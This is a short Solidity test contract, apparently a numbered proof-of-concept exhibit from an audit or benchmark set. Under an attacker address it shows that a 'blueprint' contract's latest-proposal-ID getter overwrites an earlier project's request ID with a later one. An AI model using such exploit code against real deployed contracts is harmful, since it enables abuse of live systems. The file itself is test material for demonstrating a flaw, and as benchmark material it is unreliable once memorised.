// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L00_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projectA, "base64A", "https://a.example");
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, "base64B", "https://b.example");
        vm.stopPrank();

        // The overwrite mechanism: latest getter now returns only B's requestID.
        bytes32 latest = blueprint.getLatestProposalRequestID(attacker);
        assertEq(latest, reqB, "latest should be B");
        assertTrue(latest != reqA, "latest overwritten - A's ID lost from latest getter");
    }
}
